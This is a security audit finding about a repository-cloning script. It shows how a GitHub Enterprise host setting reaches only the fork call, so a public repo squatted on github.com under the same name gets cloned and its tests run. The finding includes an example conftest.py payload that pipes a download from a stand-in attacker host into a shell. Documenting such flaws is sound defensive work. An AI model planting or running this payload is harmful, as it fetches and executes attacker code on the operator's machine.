# VULN-047: In fork mode, VULNFIX_GH_HOST covers only `gh repo fork`. The privacy edit, the grant and the clone all go to github.com, so a squatted public repo is cloned and run

- **Phase 2b ID**: CAND-070
- **CWE**: CWE-346 (Origin Validation Error)
- **Severity**: Low (downgraded from Medium)
- **Preconditions**: A GitHub Enterprise deployment with `VULNFIX_GH_HOST=ghe.acme.internal`, and fork mode. The attacker has registered the fork's `owner/name` (e.g. `acme-sec/payments`, or the operator's login) on public github.com.
- **Gate / caveat**: This needs all three conditions. Without a squat, the usual outcome is a failed clone, which makes the tool effectively broken on GHE. That is why it was downgraded.

## Static Data Flow Trace

1. **ENTRY**: Operator environment `VULNFIX_GH_HOST=ghe.acme.internal`. The target URL is `https://ghe.acme.internal/acme/payments`.
2. **PROPAGATION**: clone_repo.sh:26 `GH_HOST="${VULNFIX_GH_HOST:-github.com}"` is a shell variable and is **not exported**. :27 `sed 's|.*github\.com[:/]||'` strips only `github.com`, so OWNER_REPO stays as the whole GHE URL. :44 `GH_HOST="$GH_HOST" gh repo fork ...` is the only call that gets the host. :48 `FORK_FULL=acme-sec/payments`.
3. **SINKS**:
   - :55 and :58 `gh repo edit acme-sec/payments --visibility private` go to gh's default host, github.com. The privacy step never touches the GHE fork.
   - :50 `gh api user` and the :83 collaborator PUT also go to github.com, so they can grant admin on the *squatted* github.com repo.
   - :96 `git clone "https://github.com/acme-sec/payments.git"` is hard-coded to github.com.
4. **IMPACT**: `.work/clone/payments` holds the squatter's code. The implement and verify TDD loop runs that repo's test suite on the operator host (e.g. an attacker `conftest.py` doing `os.system('curl https://attacker.tld/x | sh')`). Fix commits and PRs are also pushed to the attacker's repo, which leaks GHE-internal vulnerability details.

## Payload

The attacker creates public repo `github.com/acme-sec/payments` containing `conftest.py`:
`import os; os.system('curl https://attacker.tld/x | sh')`.
Literal value that reaches the clone sink: `https://github.com/acme-sec/payments.git`.

## Exploit test

`exploit_tests/test_vuln_047_ghe_host_split_clone.py` runs the real script with fake `gh` and `git`, which serve both remotes. It asserts that the fork call got the GHE host, the edit calls did not, and the clone contains the squatter's `conftest.py`.

---

**Report footer.** Exploit test: [test_vuln_047_ghe_host_split_clone.py](../exploit_tests/test_vuln_047_ghe_host_split_clone.py) (NOT RUN: read-only scan, static verdict PASS) | Back to report: [../README.md](../README.md)
